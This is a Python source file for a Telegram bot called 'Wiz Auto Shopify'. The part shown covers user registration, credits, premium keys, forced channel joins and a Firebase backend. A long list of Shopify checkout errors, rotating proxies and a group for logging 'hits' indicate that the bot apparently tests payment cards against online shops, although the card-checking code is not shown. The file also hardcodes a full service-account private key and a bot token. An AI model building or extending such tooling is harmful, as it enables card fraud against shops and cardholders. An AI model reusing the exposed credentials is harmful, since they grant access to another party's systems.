import logging
import asyncio
from datetime import datetime, timedelta, timezone
from typing import Dict, Optional, List, Tuple
import pytz
import re
import aiohttp
import random
import html
import json
import concurrent.futures
from functools import wraps
import threading
import time
import requests
import string
import io
import os
import traceback
import aiofiles
import queue as queue_module

from telegram import (
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    BotCommand,
)
from telegram.error import BadRequest
from telegram.ext import (
    Application,
    CommandHandler,
    ContextTypes,
    CallbackQueryHandler,
)

import firebase_admin
from firebase_admin import credentials, db as firebase_db

# ============================================================
# FIREBASE INITIALIZATION
# ============================================================
FIREBASE_URL = "https://admin-panel-373b2-default-rtdb.firebaseio.com"

if not firebase_admin._apps:
    cred = credentials.Certificate({
        "type": "service_account",
        "project_id": "admin-panel-373b2",
        "private_key_id": "95473353bd1b1c6a1f9fce9fc4bf971100b0f740",
        "private_key": "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQDFgBUiitL+U0RB\nmA3FkDH0kPMv+CMJBUgEtrdLUFrpr/ODyaR7/9knM6Rg17tE5IFk4Jgiwicw0RBv\nIE0igdlXE1+xqCeVNd4l6dPjprBaCmioIps7xBWT0O7QT0ykRtolWzQD2ddOOjox\nJuX3lK93B84dky0FDUz+vCv2tISL0FPLAysPLSppIJYmMaLCfNf2qX/LNb+2B+Ce\nSTjryFhe3T61tPsAcuAUhbBwIKhujGPSAbaMZG3f5D/RdN5pc/vjWacSCibZU1Qm\nydLagM8UjCfFb3lUg/VVK03HQkRBx3tNm9v6pczNXY45X7Zj6BKpRFamipA7J1Kf\nvr3wCSWBAgMBAAECggEACsOgo0M4tuoErte7bGvS/soSdXTxoX5U5Tjfw/srSuni\nYxzpQGVHfLNiWQrfZvGJu3Z7cQciI3vjIhz7FA9940wn64lg+ukDZHXNk1ThVYIt\n7ETSlbVp50AJPBF0xme8LP8/CWfk+Og27FKuUJbQepoFmfQMpv+8e6fEdHJBq4Y3\n18jKF476YOY7jq4agnfSZFZ65mjEREJ+Co8eubi+9FSy3wPn90ec+2U5qkKnRmYN\n57gHDvaq97tMUaqsQzuQIRAu0Zel8c+tc7BZO2JXdWj1tqW20LKj2GdMPGDWIS+e\n2ZLC1V+a8i9Cyte3hfvbuM/+xggJqtXwiofpKgTcLwKBgQD734Rujn8SX9bOKfYz\nY4/j2twleErXom3llWc0psILIlK03vMR5cKEnvT1KOwjCMjnv8gEoAnlkqGwXrKE\nGk0y+XLi56Peptrhit+T0U++IH3RV1iAFIv9NF3vnS5XGfIuTJSvo+drg6wZRyTr\nqOy9ZAoy14T6SaGZHG3J0hHykwKBgQDIvH+VcFO1IBmi0rzbwpwiMEBz9+fTkdoi\nAWVlpTkNpuzTx8eqxCfHB2g/aTYlPZcVoJM2kIcHyhV4AeLGQHULbAwOyJmsn/Ps\noWtWdJsvi7lQLDVM1MneH3klG/JGyQCYKlS6NyJaFBrJFlCrDyN9W5vMlW8I4FBT\nGQ3DR1MwGwKBgCV1ucmDkeyWqmjhHsfHz/ewbjt4Z5EojDWwAbh38LYdNbXGztnj\nlQmKZp4rpusS/GZTRJlDgBVPuJJ1kxFIpCCnrumGT/3mTPlsYRIn+Dcrt+qxlez+\noU9YQXxIoUK9DiLKqvZwZxO7cpYT2a7e4c7NGSM0oIdk+g6+hqmUf6zXAoGBAJh0\ngTmQHCMeBBpjj0ggn9BfcTQifhFzXoYhJU9zksdJleiqfHy3ibZha81tLNBP3KVy\nVRxF3CgQVQnV9NO5NKu+HdJEjGJNAUcguZLp8MrFhbLcQIbfvYlTwgBrHzCfjDIF\nRGBBa3eaeVVr+0xPrRaSMtvISpIlOxxBlPBRBV8tAoGAFZ9SIbtU9Xg7s3tQ6xnW\npqbJGyoukZWQ8a0SnF4cKkvvvRfp6x0j+8RM9YeJ09Dn02jKkwt5sVZNIRVtyFTF\nJMO2xtHq29Vkbm2SNoLrHQ4h31v+pACbxi9L08tXVEgmP8j2/1YVi6Zf4X5hCyRP\nF/XVdV+AckenTAUJzN1SkM8=\n-----END PRIVATE KEY-----\n",
        "client_email": "firebase-adminsdk-fbsvc@admin-panel-373b2.iam.gserviceaccount.com",
        "client_id": "109699454573364469636",
        "auth_uri": "https://accounts.google.com/o/oauth2/auth",
        "token_uri": "https://oauth2.googleapis.com/token",
        "auth_provider_x509_cert_url": "https://www.googleapis.com/oauth2/v1/certs",
        "client_x509_cert_url": "https://www.googleapis.com/robot/v1/metadata/x509/firebase-adminsdk-fbsvc%40admin-panel-373b2.iam.gserviceaccount.com",
        "universe_domain": "googleapis.com"
    })
    firebase_admin.initialize_app(cred, {
        'databaseURL': FIREBASE_URL
    })

ERROR_LOG_FILE = "bot_errors.log"
BOT_LOCKED = False

if not os.path.exists(ERROR_LOG_FILE):
    with open(ERROR_LOG_FILE, "w", encoding="utf-8") as f:
        f.write("")


async def log_error(e: Exception, context: str = ""):
    """Log error to file with full details"""
    try:
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        error_type = type(e).__name__
        error_msg = str(e)
        tb = traceback.format_exc()

        tb_list = traceback.extract_tb(e.__traceback__) if e.__traceback__ else []
        if tb_list:
            last_frame = tb_list[-1]
            filename = os.path.basename(last_frame.filename)
            line_no = last_frame.lineno
            func_name = last_frame.name
        else:
            filename = "Unknown"
            line_no = 0
            func_name = "Unknown"

        log_entry = f"""
{'='*60}
TIMESTAMP: {timestamp}
ERROR TYPE: {error_type}
ERROR MSG: {error_msg}
FILE: {filename}
LINE: {line_no}
FUNCTION: {func_name}
CONTEXT: {context}
TRACEBACK:
{tb}
{'='*60}
"""
        async with aiofiles.open(ERROR_LOG_FILE, "a", encoding="utf-8") as f:
            await f.write(log_entry)
    except Exception:
        with open(ERROR_LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"{datetime.now()} - CRITICAL: Failed to log error properly\n")


def log_error_decorator(func):
    """Decorator to catch and log errors in async functions"""
    @wraps(func)
    async def wrapper(*args, **kwargs):
        try:
            return await func(*args, **kwargs)
        except Exception as e:
            await log_error(e, f"Function: {func.__name__}")
            return None
    return wrapper


def async_error_handler(func):
    """Decorator for handlers to prevent crashes"""
    @wraps(func)
    async def wrapper(*args, **kwargs):
        try:
            return await func(*args, **kwargs)
        except Exception as e:
            await log_error(e, f"Handler: {func.__name__}")
            return None
    return wrapper


BOT_TOKEN = "8682486229:AAFi8gfRC-Iu0ndWWklhPxBhojjicAy1OaU"

CHANNEL_LINK = "https://t.me/+rMpgS3u--Tw5ODI0"
GROUP_LINK = "https://t.me/+VmxgYLWWE8YwNzJk"
BULLET_GROUP_LINK = "https://t.me/+VmxgYLWWE8YwNzJk"

WELCOME_IMAGE_URL = "https://i.ibb.co/vx92Qc96/1000474425.png"

API_URLS = [
    "http://144.126.158.37:8200",
]

OWNER_IDS = [6606762486, 8612511640]

CPU_COUNT = os.cpu_count() or 8
executor = concurrent.futures.ThreadPoolExecutor(
    max_workers=min(CPU_COUNT * 16, 32)
)
API_SEMAPHORE = asyncio.Semaphore(900)

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

HIT_LOG_GROUP_ID = -1003798029292

MTXT_SESSIONS = {}

DEV_NAME = "X LUFFY"
DEV_LINK = "https://t.me/theaadikoder"

KEYS_DATA = {}
BANNED_USERS = {}
PREMIUM_USERS = {}


def _get_mtxt_http_session() -> aiohttp.ClientSession:
    """Get or create persistent HTTP session for API calls"""
    sess = getattr(_get_mtxt_http_session, "session", None)
    if sess is None or sess.closed:
        connector = aiohttp.TCPConnector(limit=100, ttl_dns_cache=300, ssl=False)
        sess = aiohttp.ClientSession(
            connector=connector,
            timeout=aiohttp.ClientTimeout(total=60)
        )
        _get_mtxt_http_session.session = sess
    return sess


RETRY_ERRORS = [
    'r4 token empty', 'risky', 'r2 id empty', 'r3 token empty',
    'product not found', 'product id is empty', 'products', 'handle is empty',
    'receipt id is empty', 'site error! status: 429', 'receipt_empty',
    'site error', 'api_error', 'not shopify', 'no products',
    'step 1 failed: missing stableid, buildid, or sourcetoken',
    'no valid products', 'proxy error', 'session token failed',
    'payments_positive_amount_expected', 'decision_rule_block',
    'payment method not available', 'no valid payment method found',
    'validation_custom', 'mismatched_bill', 'invalid_payment_method',
    'payments_invalid_payment_attributes', 'merchandise_out_of_stock',
    'delivery_address', 'merchandise_expected_price_mismatch',
    'buyer_identity_presentment_currency_does_not_match',
    'session null', 'negotiate null', 'result null', 'seller proposal null',
    'no running total', 'no delivery data', 'no payment method', 'graphql error',
    'no proposal data', 'invalid json', 'login required', 'checkpoint denied',
    'throttled', 'negotiation failed', 'site not supported',
    'payment not available', 'empty submit', 'submit rejected', 'no receipt',
    'no receipt id', 'payment token failed', 'change proxy', 'cart failed',
    'captcha required', 'submit success no receipt', 'order total changed',
    'payment method unavailable', 'poll receipt id empty', 'unknown result',
    'card error', 'hcaptcha detected', 'hcaptcha_detected', 'captcha_required',
    'payment method is not shopify!', 'payment method identifier is empty',
    'payments_proposed_gateway_unavailable',
    'payments_invalid_gateway_for_development_store',
    'payments_payment_flexibility_terms_id_mismatch',
    'dead_site', 'not_shopi', 'no_products', 'no_valid_products', 'proxy_error',
    'fail_payment_token', 'token_fail', 'unknown_error', 'tax ammount empty',
    'tax_new_tax_must_be_accepted', 'delivery ammount empty', 'del ammount empty',
    'delivery_company_required', 'delivery_delivery_line_detail_changed',
    'delivery_no_delivery_strategy_available', 'delivery rates are empty',
    'shipping info is empty', 'buyer_identity_currency_not_supported_by_shop',
    'card token is empty', 'session token not found',
    '$x_checkout_one_session_token', 'token empty', 'token not found',
    'invalid_tokeñ', 'artifact_dissatisfaction',
    'unable to get payment token: 0, message=', 'invalid_response',
    'invalid url', 'invalid json format or missing/invalid products key',
    'invalid json format or missing products key', 'stock_problems',
    'stock-problems', 'item is out of stock',
    'this product is currently unavailable.',
    'this item is currently out of stock but will be shipped once available.',
    'some items in your cart are no longer available. please update your cart.',
    'sold out.', 'merchandise_out_of_stock', 'waiting_pending_terms',
    'processing_error', 'tax/price changed - max retries (3) reached',
    'site error! status: 404', 'site error! status: 401',
    'site error! status: 402', 'site requires login!',
    'site not supported for now!', 'bad site', 'not shopify!',
    'failed to get token', 'failed to get checkout',
    'failed to get shipping rates', 'captcha at checkout - use good proxies!',
    'connection error', 'connection error!', 'connection failed', 'timed out',
    'access denied', 'cloudflare', 'failed', 'error', 'error in 1st req',
    'error in 1 req', 'error processing card', 'server error', 'client error',
    'internal server error', 'service unavailable', 'bad gateway',
    'gateway timeout', '504', 'http error', 'http_error_504',
    'empty reply from server', 'tlsv1 alert', 'ssl routines',
    'openssl ssl_connect', 'could not resolve', 'could not resolve host',
    'domain name not found', 'name or service not known', 'resolve',
    'curl error', 'connect tunnel failed', 'amount_too_small',
    'change proxy or site', 'na', 'n/a', 'item'
]

HARDCODED_PROXIES = []
SITES = []


def load_config_from_firebase():
    """Load HARDCODED_PROXIES and SITES from Firebase"""
    global HARDCODED_PROXIES, SITES
    try:
        ref = firebase_db.reference('/config/proxies')
        proxies_data = ref.get()
        HARDCODED_PROXIES = proxies_data if isinstance(proxies_data, list) else []

        ref = firebase_db.reference('/config/sites')
        sites_data = ref.get()
        SITES = sites_data if isinstance(sites_data, list) else []
        logger.info(f"Loaded {len(HARDCODED_PROXIES)} proxies and {len(SITES)} sites from Firebase")
    except Exception as e:
        logger.error(f"Error loading config from Firebase: {e}")
        HARDCODED_PROXIES = []
        SITES = []


load_config_from_firebase()


class FirebaseDatabase:
    def __init__(self):
        self.base_url = FIREBASE_URL
        self.timeout = 10

    def _make_request(self, method, path, data=None):
        clean_path = path if path.endswith(".json") else f"{path}.json"
        url = f"{self.base_url}{clean_path}"
        try:
            if method == 'GET':
                response = requests.get(url, timeout=self.timeout)
            elif method == 'PUT':
                response = requests.put(url, json=data, timeout=self.timeout)
            elif method == 'PATCH':
                response = requests.patch(url, json=data, timeout=self.timeout)
            elif method == 'DELETE':
                response = requests.delete(url, timeout=self.timeout)
            else:
                return None

            if response.status_code in [200, 204]:
                return response.json() if response.content else {}
            return None
        except Exception as e:
            logger.error(f"Firebase request error: {e}")
            return None

    def register_user(self, user_id: int, username: str, first_name: str, last_name: str = ""):
        user_path = f"/users/{user_id}"
        user_data = {
            'user_id': user_id,
            'username': username or "",
            'first_name': first_name or "User",
            'last_name': last_name or "",
            'registered_at': datetime.now().isoformat(),
            'last_claim': None,
            'credits': 1000,
            'is_verified': False,
            'plan': 'free',
            'redeemed_keys': 0,
            'premium_expiry': None,
            'registered': True
        }
        return self._make_request('PATCH', user_path, user_data)

    def get_user(self, user_id: int):
        user_path = f"/users/{user_id}"
        data = self._make_request('GET', user_path)
        if data and isinstance(data, dict):
            if data.get('registered_at') and isinstance(data['registered_at'], str):
                try:
                    data['registered_at'] = datetime.fromisoformat(data['registered_at'])
                except Exception:
                    pass
            if data.get('last_claim') and isinstance(data['last_claim'], str):
                try:
                    data['last_claim'] = datetime.fromisoformat(data['last_claim'])
                except Exception:
                    pass
            if data.get('premium_expiry') and isinstance(data['premium_expiry'], str):
                try:
                    data['premium_expiry'] = datetime.fromisoformat(data['premium_expiry'])
                except Exception:
                    data['premium_expiry'] = None
        return data

    def update_credits(self, user_id: int, credits: int):
        return self._make_request('PATCH', f"/users/{user_id}", {'credits': max(0, int(credits))})

    def update_claim_time(self, user_id: int):
        return self._make_request('PATCH', f"/users/{user_id}", {'last_claim': datetime.now().isoformat()})

    def set_verified(self, user_id: int, verified: bool = True):
        return self._make_request('PATCH', f"/users/{user_id}", {'is_verified': verified})

    def user_exists(self, user_id: int):
        return self.get_user(user_id) is not None

    def set_premium(self, user_id: int, days: int):
        expiry = datetime.now() + timedelta(days=days)
        return self._make_request('PATCH', f"/users/{user_id}", {
            'plan': 'Premium',
            'premium_expiry': expiry.isoformat()
        })

    def remove_premium(self, user_id: int):
        return self._make_request('PATCH', f"/users/{user_id}", {
            'plan': 'free',
            'premium_expiry': None
        })

    def is_premium(self, user_id: int) -> bool:
        user = self.get_user(user_id)
        if not user or user.get('plan') == 'free':
            return False
        expiry = user.get('premium_expiry')
        if expiry and isinstance(expiry, datetime):
            return expiry > datetime.now()
        return False

    def increment_redeemed_keys(self, user_id: int):
        user = self.get_user(user_id)
        current = int(user.get('redeemed_keys', 0)) if user else 0
        return self._make_request('PATCH', f"/users/{user_id}", {'redeemed_keys': current + 1})

    def get_all_users(self) -> List[int]:
        data = self._make_request('GET', '/users')
        if data and isinstance(data, dict):
            out = []
            for uid in data.keys():
                try:
                    out.append(int(uid))
                except ValueError:
                    pass
            return out
        return []


db = FirebaseDatabase()


async def update_bot_online_status(status: bool = True):
    try:
        ref = firebase_db.reference('/bot/status')
        ref.set({
            'online': status,
            'lastSeen': datetime.now().isoformat()
        })
        logger.info(f"Bot status updated to: {'Online' if status else 'Offline'}")
    except Exception as e:
        logger.error(f"Error updating bot status: {e}")


def update_bot_online_status_sync(status: bool = True):
    try:
        ref = firebase_db.reference('/bot/status')
        ref.set({
            'online': status,
            'lastSeen': datetime.now().isoformat()
        })
        print(f"✅ Bot status updated to: {'Online' if status else 'Offline'}")
    except Exception as e:
        print(f"❌ Error updating bot status: {e}")


def generate_key() -> str:
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))


async def is_banned_user(user_id: int) -> bool:
    return user_id in BANNED_USERS


async def ban_user(user_id: int, admin_id: int):
    BANNED_USERS[user_id] = admin_id


async def unban_user(user_id: int) -> bool:
    if user_id in BANNED_USERS:
        del BANNED_USERS[user_id]
        return True
    return False


def banned_user_message() -> str:
    return "🚫 𝒀𝒐𝒖 𝒂𝒓𝒆 𝒃𝒂𝒏𝒏𝒆𝒅 𝒇𝒓𝒐𝒎 𝒖𝒔𝒊𝒏𝒈 𝒕𝒉𝒊𝒔 𝒃𝒐𝒕."


def format_credits(credits: int) -> str:
    return f"{credits:,}"


def get_bullet_link() -> str:
    return f'<a href="{BULLET_GROUP_LINK}">X LUFFY</a>'


def get_small_bullet() -> str:
    return f'<a href="{BULLET_GROUP_LINK}">✗</a>'


def get_dots_bullet() -> str:
    return f'<a href="{BULLET_GROUP_LINK}">...</a>'


def get_india_time():
    tz = pytz.timezone('Asia/Kolkata')
    return datetime.now(tz).strftime('%I:%M %p')


def get_full_date():
    tz = pytz.timezone('Asia/Kolkata')
    return datetime.now(tz).strftime('%Y-%m-%d')


async def send_welcome_message(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id: int = None):
    bullet_link = get_bullet_link()
    if user_id:
        user = db.get_user(user_id)
        username = (user.get('username') or user.get('first_name')) if user else "User"
    else:
        username = update.effective_user.first_name

    welcome_text = f"""
┣━━━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [𝙒𝙚𝙡𝙘𝙤𝙢𝙚] ━━━┫
━━━━━━━━━━━━━━━━━━━━━━
👋  𝙃𝙮𝙮  {html.escape(str(username))} 𝙒𝙚𝙡𝙘𝙤𝙢𝙚 𝙏𝙤 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 𝘽𝙤𝙩 !
━━━━━━━━━━━━━━━━━━━━━━
➥ /register - 𝙁𝙞𝙧𝙨𝙩 𝙍𝙚𝙜𝙞𝙨𝙩𝙚𝙧
➥ /claim - 𝘾𝙤𝙡𝙡𝙚𝙘𝙩 𝘿𝙖𝙞𝙡𝙮 𝙋𝙤𝙞𝙣𝙩𝙨
➥ /credits - 𝙎𝙝𝙤𝙬 𝘾𝙧𝙚𝙙𝙞𝙩𝙨
➥ /cmds - 𝙎𝙝𝙤𝙬 𝘼𝙡𝙡 𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝘿𝙚𝙫 : [{bullet_link}] ☘️
"""
    await update.message.reply_text(welcome_text, parse_mode='HTML')
    await update.message.reply_photo(photo=WELCOME_IMAGE_URL)


async def send_welcome_back_message(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id: int):
    bullet_link = get_bullet_link()
    user = db.get_user(user_id)
    if not user:
        return

    username = html.escape(str(user.get('username') or user.get('first_name')))
    credits_val = user.get('credits', 0)
    plan = user.get('plan', 'free')

    if user_id in OWNER_IDS or db.is_premium(user_id):
        credits_display = "Unlimited"
        plan_display = "Premium"
    else:
        credits_display = format_credits(credits_val)
        plan_display = plan

    welcome_back_text = f"""
━━━━━━━━━━━━━━━━━━━━━━
👋  𝙃𝙮𝙮  {username} 𝙒𝙚𝙡𝙘𝙤𝙢𝙚 𝘽𝙖𝙘𝙠 𝙏𝙤 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 𝘽𝙤𝙩 !
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝙐𝙨𝙚𝙧 𝙄𝙙  : {user_id}
➥ 𝙐𝙨𝙚𝙧𝙣𝙖𝙢𝙚 : {username}
➥ 𝘾𝙧𝙚𝙙𝙞𝙩𝙨  : {credits_display}
➥ 𝙋𝙡𝙖𝙣 : {plan_display}
➥ 𝘿𝙖𝙩𝙚 : {get_full_date()}
➥ 𝙏𝙞𝙢𝙚 : {get_india_time()}
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝙋𝙡𝙚𝙖𝙨𝙚 𝘾𝙡𝙞𝙘𝙠 𝙏𝙝𝙚 𝘽𝙪𝙩𝙩𝙤𝙣 𝘽𝙚𝙡𝙤𝙬 𝙏𝙤 𝙋𝙧𝙤𝙘𝙚𝙚𝙙 👇
━━━━━━━━━━━━━━━━━━━━━━
➥ /claim - 𝘾𝙤𝙡𝙡𝙚𝙘𝙩 𝘿𝙖𝙞𝙡𝙮 𝙋𝙤𝙞𝙣𝙩𝙨
➥ /credits - 𝙎𝙝𝙤𝙬 𝘾𝙧𝙚𝙙𝙞𝙩𝙨
➥ /cmds - 𝙎𝙝𝙤𝙬 𝘼𝙡𝙡 𝘾𝙤𝙢𝙢𝙖𝙣𝙙𝙨
━━━━━━━━━━━━━━━━━━━━━━
➥ 𝘿𝙚𝙫 : [{bullet_link}] ☘️
"""
    await update.message.reply_photo(
        photo=WELCOME_IMAGE_URL,
        caption=welcome_back_text,
        parse_mode='HTML'
    )


GROUP_ID = -1006099407430
GROUP_USERNAME = "+VmxgYLWWE8YwNzJk"
CHANNEL_ID = -1005903290297
CHANNEL_USERNAME = "+rMpgS3u--Tw5ODI0"
FORCE_JOIN_IMAGE = "https://i.ibb.co/1Y9j5Gk3/1000464712.jpg"

force_join_logger = logging.getLogger("force_join")
force_join_logger.setLevel(logging.INFO)


async def safe_get_member(bot, chat_id: int, user_id: int):
    try:
        member = await bot.get_chat_member(chat_id, user_id)
        force_join_logger.info(f"[DEBUG] User {user_id} in {chat_id}: {member.status}")
        return member.status
    except Exception as e:
        force_join_logger.warning(f"[SAFE CHECK] Failed to get member {user_id} in {chat_id}: {e}")
        return None


async def is_user_joined(bot, user_id: int) -> bool:
    valid_statuses = ("member", "administrator", "creator")

    group_status = await safe_get_member(bot, GROUP_ID, user_id)
    if group_status not in valid_statuses:
        force_join_logger.warning(f"User {user_id} NOT in group ({group_status})")
        return False

    channel_status = await safe_get_member(bot, CHANNEL_ID, user_id)
    if channel_status not in valid_statuses:
        force_join_logger.warning(f"User {user_id} NOT in channel ({channel_status})")
        return False

    force_join_logger.info(f"User {user_id} is in group & channel ✅")
    return True


def force_join(func):
    @wraps(func)
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE, *args, **kwargs):
        if not update.effective_user:
            return
        user_id = update.effective_user.id

        if update.message and update.message.text and update.message.text.startswith("/start"):
            return await func(update, context, *args, **kwargs)

        try:
            joined = await is_user_joined(context.bot, user_id)
        except Exception as e:
            logger.warning(f"Force join error: {e}")
            joined = False

        if not joined:
            keyboard = [
                [InlineKeyboardButton("📢 Join Group", url=f"https://t.me/{GROUP_USERNAME}")],
                [InlineKeyboardButton("📡 Join Channel", url=f"https://t.me/{CHANNEL_USERNAME}")],
                [InlineKeyboardButton("✅ I have joined", callback_data="check_joined")]
            ]
            reply_markup = InlineKeyboardMarkup(keyboard)
            caption_text = (
                "❌ 𝗨𝗻𝗹𝗼𝗰𝗸 𝗮𝗰𝗰𝗲𝘀𝘀 𝘁𝗼 𝘁𝗵𝗲 𝗯𝗼𝘁 𝗯𝘆 𝗷𝗼𝗶𝗻𝗶𝗻𝗴 "
                "𝗼𝘂𝗿 𝗰𝗵𝗮𝗻𝗻𝗲𝗹 𝗮𝗻𝗱 𝗴𝗿𝗼𝘂𝗽 👇\n\n"
                "🔒 𝗔𝗹𝗹 𝗳𝗲𝗮𝘁𝘂𝗿𝗲𝘀 𝗮𝗿𝗲 𝗿𝗲𝘀𝘁𝗿𝗶𝗰𝘁𝗲𝗱.\n"
                "✅ 𝗝𝗼𝗶𝗻 𝗯𝗼𝘁𝗵 𝘁𝗼 𝘂𝗻𝗹𝗼𝗰𝗸."
            )
            target = update.message or (update.callback_query.message if update.callback_query else None)
            if not target:
                return
            await target.reply_photo(
                photo=FORCE_JOIN_IMAGE,
                caption=caption_text,
                reply_markup=reply_markup
            )
            return

        return await func(update, context, *args, **kwargs)

    return wrapper


async def check_joined_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    if not query or not query.from_user:
        return

    user_id = query.from_user.id
    force_join_logger.info(f"Callback triggered by user {user_id}")
    joined = await is_user_joined(context.bot, user_id)

    if joined:
        await query.answer("✅ Access granted! You can now use the bot.", show_alert=True)
        try:
            await query.edit_message_caption(
                "✨ 𝗪𝗲𝗹𝗰𝗼𝗺𝗲!\n\n"
                "🎉 You have successfully joined the group & channel.\n"
                "🚀 Enjoy using the bot!"
            )
        except Exception:
            pass
    else:
        await query.answer("❌ You still need to join both!", show_alert=True)


async def check_maintenance(command_name: str, user_id: int) -> bool:
    if user_id in OWNER_IDS:
        return False
    try:
        if firebase_db.reference(f'/maintenance/{command_name}').get():
            return True
        return bool(firebase_db.reference('/maintenance/global').get())
    except Exception:
        return False


def maintenance_check(command_name: str):
    def decorator(func):
        @wraps(func)
        async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE, *args, **kwargs):
            user_id = update.effective_user.id if update.effective_user else 0
            if await check_maintenance(command_name, user_id):
                if update.message:
                    await update.message.reply_text("ᯓ➤ 𝙏𝙝𝙞𝙨 𝙘𝙤𝙢𝙢𝙖𝙣𝙙 𝙞𝙨 𝙪𝙣𝙙𝙚𝙧 𝙢𝙖𝙞𝙣𝙩𝙚𝙣𝙖𝙣𝙘𝙚.")
                elif update.callback_query:
                    await update.callback_query.answer("Command under maintenance", show_alert=True)
                return
            return await func(update, context, *args, **kwargs)
        return wrapper
    return decorator


@force_join
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_data = db.get_user(user.id)

    await update_bot_online_status(True)

    try:
        firebase_db.reference(f'/users/{user.id}/started').set(True)
        firebase_db.reference(f'/users/{user.id}/online').set(True)
    except Exception:
        pass

    if not user_data:
        await send_welcome_message(update, context)
        join_text = f"""┣━━━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [𝙅𝙤𝙞𝙣 𝙁𝙞𝙧𝙨𝙩] ━━━┫
━━━━━━━━━━━━━━━━━━━━━━
📢 <b>𝘽𝙚𝙛𝙤𝙧𝙚 𝙍𝙚𝙜𝙞𝙨𝙩𝙚𝙧𝙞𝙣𝙜, 𝙋𝙡𝙚𝙖𝙨𝙚 𝙅𝙤𝙞𝙣 :</b>
━━━━━━━━━━━━━━━━━━━━━━
➥ 1️⃣ <b>𝘾𝙝𝙖𝙣𝙣𝙚𝙡 :</b> <a href="{CHANNEL_LINK}">𝙒𝙞𝙯 𝘾𝙝𝙖𝙣𝙣𝙚𝙡</a>
➥ 2️⃣ <b>𝙂𝙧𝙤𝙪𝙥 :</b> <a href="{GROUP_LINK}">𝙒𝙞𝙯 𝙂𝙧𝙤𝙪𝙥</a>
━━━━━━━━━━━━━━━━━━━━━━
✅ 𝘼𝙛𝙩𝙚𝙧 𝙅𝙤𝙞𝙣𝙞𝙣𝙜, 𝙐𝙨𝙚 /register 𝙏𝙤 𝙎𝙩𝙖𝙧𝙩 !
━━━━━━━━━━━━━━━━━━━━━━"""
        keyboard = [
            [
                InlineKeyboardButton("📢 Join Channel", url=CHANNEL_LINK),
                InlineKeyboardButton("👥 Join Group", url=GROUP_LINK)
            ],
            [InlineKeyboardButton("✅ Verify Membership", callback_data="verify_join")]
        ]
        await update.message.reply_text(join_text, parse_mode='HTML', reply_markup=InlineKeyboardMarkup(keyboard))
    else:
        await send_welcome_back_message(update, context, user.id)


@force_join
@maintenance_check('register')
async def register(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_data = db.get_user(user.id)

    if user_data and user_data.get('is_verified'):
        await update.message.reply_text(
            f"✅ You're already registered!\n"
            f"💰 Credits: {format_credits(user_data.get('credits', 0))}"
        )
        return

    keyboard = [
        [
            InlineKeyboardButton("📢 Join Channel", url=CHANNEL_LINK),
            InlineKeyboardButton("👥 Join Group", url=GROUP_LINK)
        ],
        [InlineKeyboardButton("✅ Verify Membership", callback_data="verify_join")]
    ]
    await update.message.reply_text(
        f"""
┣━━━ 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 [𝙑𝙚𝙧𝙞𝙛𝙞𝙘𝙖𝙩𝙞𝙤𝙣] ━━━┫
━━━━━━━━━━━━━━━━━━━━━━
👋 𝙒𝙚𝙡𝙘𝙤𝙢𝙚 𝙏𝙤 𝙒𝙞𝙯 𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 𝘽𝙤𝙩 !
━━━━━━━━━━━━━━━━━━━━━━
📢 <b>𝘽𝙚𝙛𝙤𝙧𝙚 𝙍𝙚𝙜𝙞𝙨𝙩𝙚𝙧𝙞𝙣𝙜, 𝙋𝙡𝙚𝙖𝙨𝙚 𝙅𝙤𝙞𝙣 :</b>
━━━━━━━━━━━━━━━━━━━━━━
➥ 1️⃣ <b>𝘾𝙝𝙖𝙣𝙣𝙚𝙡 :</b> <a href="{CHANNEL_LINK}">𝙒𝙞𝙯 𝘾𝙝𝙖𝙣𝙣𝙚𝙡</a>
➥ 2️⃣ <b>𝙂𝙧𝙤𝙪𝙥 :</b> <a href="{GROUP_LINK}">𝙒𝙞𝙯 𝙂𝙧𝙤𝙪𝙥</a>
━━━━━━━━━━━━━━━━━━━━━━
✅ 𝘼𝙛𝙩𝙚𝙧 𝙅𝙤𝙞𝙣𝙞𝙣𝙜, 𝘾𝙡𝙞𝙘𝙠 <b>𝙑𝙚𝙧𝙞𝙛𝙮 𝙈𝙚𝙢𝙗𝙚𝙧𝙨𝙝𝙞𝙥</b> 𝘽𝙪𝙩𝙩𝙤𝙣 𝘽𝙚𝙡𝙤𝙬 👇
━━━━━━━━━━━━━━━━━━━━━━
""",
        parse_mode="HTML",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )


async def verify_join_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    user = query.from_user
    user_data = db.get_user(user.id)

    if user_data and user_data.get('is_verified'):
        await query.edit_message_text(
            f"✅ You're already registered!\n"
            f"💰 Credits: {format_credits(user_data.get('credits', 0))}"
        )
        return

    db.register_user(
        user_id=user.id,
        username=user.username or "",
        first_name=user.first_name or "User",
        last_name=user.last_name or ""
    )
